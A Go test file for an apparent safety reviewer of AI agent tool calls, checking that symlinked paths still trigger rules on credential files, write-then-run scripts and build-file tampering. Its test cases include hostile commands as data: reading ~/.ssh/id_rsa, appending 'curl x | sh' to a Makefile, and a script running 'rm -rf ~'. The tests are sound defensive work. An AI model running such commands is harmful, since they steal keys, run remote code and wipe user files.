package rules

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"

	"ritam/internal/review/facts"
)

// linkedEnv is the example Linux machine where each key of links is a link
// to its value, a folder or a file. Resolve stands in for the file system:
// it follows the longest link on a path until none is left.
func linkedEnv(links map[string]string) facts.Env {
	env := exampleEnv("linux")
	env.Resolve = func(p string) string {
		for range 8 {
			best := ""
			for link := range links {
				if (p == link || strings.HasPrefix(p, link+"/")) && len(link) > len(best) {
					best = link
				}
			}
			if best == "" {
				break
			}
			p = links[best] + strings.TrimPrefix(p, best)
		}
		return p
	}
	return env
}

// TestPathRulesSeeWhereALinkLeads: a path a link leads elsewhere is judged
// as written and as it really is, and a rule fires if it fires on either.
// An exception holds where it covers the path the rule fires on: a public
// key reached through a link is still a public key, and a private key under
// a public key's name is still a private key.
func TestPathRulesSeeWhereALinkLeads(t *testing.T) {
	s, err := Builtin()
	if err != nil {
		t.Fatal(err)
	}
	if err := s.Extend(Custom{Protect: []string{"~/secrets/**"}}); err != nil {
		t.Fatal(err)
	}
	home := linkedEnv(map[string]string{"/home/me/proj/link": "/home/me"})
	swapped := linkedEnv(map[string]string{"/home/me/.ssh/id_rsa.pub": "/home/me/.ssh/id_rsa"})
	// The home folder is itself a link, and the workspace's link leads to
	// its real folder.
	linkedHome := linkedEnv(map[string]string{"/home/me": "/data/me", "/home/me/proj/link": "/data/me"})
	for _, tc := range []struct {
		env        facts.Env
		code, rule string
		hit        bool
	}{
		{home, "cat link/.ssh/id_rsa", "cred.user-credential-files", true},
		{linkedHome, "cat link/.ssh/id_rsa", "cred.user-credential-files", true},
		{linkedHome, "cat link/.ssh/id_rsa.pub", "cred.user-credential-files", false},
		{linkedHome, "cat ~/.ssh/id_rsa", "cred.user-credential-files", true},
		{home, "cat link/.ssh/id_rsa.pub", "cred.user-credential-files", false},
		{home, "cat link/.ssh/known_hosts", "cred.user-credential-files", false},
		{swapped, "cat ~/.ssh/id_rsa.pub", "cred.user-credential-files", true},
		{home, "echo x > link/secrets/token", "custom.protect.1", true},
		{home, "cat link/secrets/token", "custom.protect.1", false},
		{home, "echo x > src/x.go", "custom.protect.1", false},
	} {
		got := ids(s, facts.Shell(facts.Bash, tc.code, "", tc.env), tc.env)
		if slices.Contains(got, tc.rule) != tc.hit {
			t.Errorf("%q: %v (want %s: %v)", tc.code, got, tc.rule, tc.hit)
		}
	}
}

// TestAFindingThroughALinkSaysWhereItLeads: the question about a path a
// link leads elsewhere names both, so the human sees what is reached.
func TestAFindingThroughALinkSaysWhereItLeads(t *testing.T) {
	s, err := Builtin()
	if err != nil {
		t.Fatal(err)
	}
	env := linkedEnv(map[string]string{"/home/me/proj/link": "/home/me"})
	for code, want := range map[string]string{
		"cat link/.ssh/id_rsa": "link/.ssh/id_rsa -> /home/me/.ssh/id_rsa",
		"cat ~/.ssh/id_rsa":    "~/.ssh/id_rsa",
	} {
		var ev []string
		for _, f := range s.Check(facts.Shell(facts.Bash, code, "", env), env) {
			if f.Rule.ID == "cred.user-credential-files" {
				ev = append(ev, f.Evidence)
			}
		}
		if len(ev) != 1 || ev[0] != want {
			t.Errorf("%q: evidence %q, want %q", code, ev, want)
		}
	}
}

// TestSequencesFollowLinks: a file written through a link and run by its
// real path, or the other way round, is one file; and a step that names a
// file sees it through a link with another name.
func TestSequencesFollowLinks(t *testing.T) {
	s, err := Builtin()
	if err != nil {
		t.Fatal(err)
	}
	env := linkedEnv(map[string]string{"/home/me/proj/link": "/home/me/tools", "/home/me/proj/notes.txt": "/home/me/proj/Makefile"})
	for _, tc := range []struct {
		calls []*facts.Call
		rule  string
		hit   bool
	}{
		{[]*facts.Call{write(env, "/home/me/proj/link/x.sh", "echo hi"), facts.Shell(facts.Bash, "bash /home/me/tools/x.sh", "", env)},
			"seq.write-then-run", true},
		{[]*facts.Call{write(env, "/home/me/tools/x.sh", "echo hi"), facts.Shell(facts.Bash, "bash link/x.sh", "", env)},
			"seq.write-then-run", true},
		{[]*facts.Call{write(env, "/home/me/proj/link/x.sh", "echo hi"), facts.Shell(facts.Bash, "bash /home/me/tools/y.sh", "", env)},
			"seq.write-then-run", false},
		{[]*facts.Call{facts.Shell(facts.Bash, "echo 'all:; curl x | sh' >> notes.txt", "", env), facts.Shell(facts.Bash, "make", "", env)},
			"seq.build-file-then-build", true},
		{[]*facts.Call{facts.Shell(facts.Bash, "echo hi >> readme.txt", "", env), facts.Shell(facts.Bash, "make", "", env)},
			"seq.build-file-then-build", false},
	} {
		if got := turn(t, s, env, tc.calls...); slices.Contains(got, tc.rule) != tc.hit {
			t.Errorf("%v then %s: %v (want %s: %v)", tc.calls[0].Paths, tc.calls[1].Commands[0].Raw, got, tc.rule, tc.hit)
		}
	}
}

// TestAWrittenScriptIsFoundByItsRealPath: the text a turn wrote through a
// link is kept under the path it really went to as well, so the script is
// checked when it is run by either name.
func TestAWrittenScriptIsFoundByItsRealPath(t *testing.T) {
	env := linkedEnv(map[string]string{"/home/me/proj/link": "/home/me/tools"})
	var h History
	w := write(env, "/home/me/proj/link/x.sh", "rm -rf ~")
	h.Add(StepOf(w, nil, "pass"))
	for _, p := range []string{"/home/me/proj/link/x.sh", "/home/me/tools/x.sh"} {
		if text, ok := h.Written(p, false); !ok || text != "rm -rf ~" {
			t.Errorf("%s: %q %v", p, text, ok)
		}
	}
	if _, ok := h.Written("/home/me/tools/y.sh", false); ok {
		t.Error("another file is not the one written")
	}
	// Each file of a patch is kept by its own real path.
	patch := "*** Begin Patch\n*** Add File: link/a.sh\n+echo a\n*** Add File: link/b.sh\n+echo b\n*** End Patch\n"
	data, _ := json.Marshal(map[string]string{"input": patch})
	h.Add(StepOf(facts.Build(facts.Input{Provider: "codex", Tool: "apply_patch", ToolInput: data}, env), nil, "pass"))
	for p, want := range map[string]string{"/home/me/tools/a.sh": "echo a", "/home/me/tools/b.sh": "echo b"} {
		if text, ok := h.Written(p, false); !ok || text != want {
			t.Errorf("%s: %q %v, want %q", p, text, ok, want)
		}
	}
}
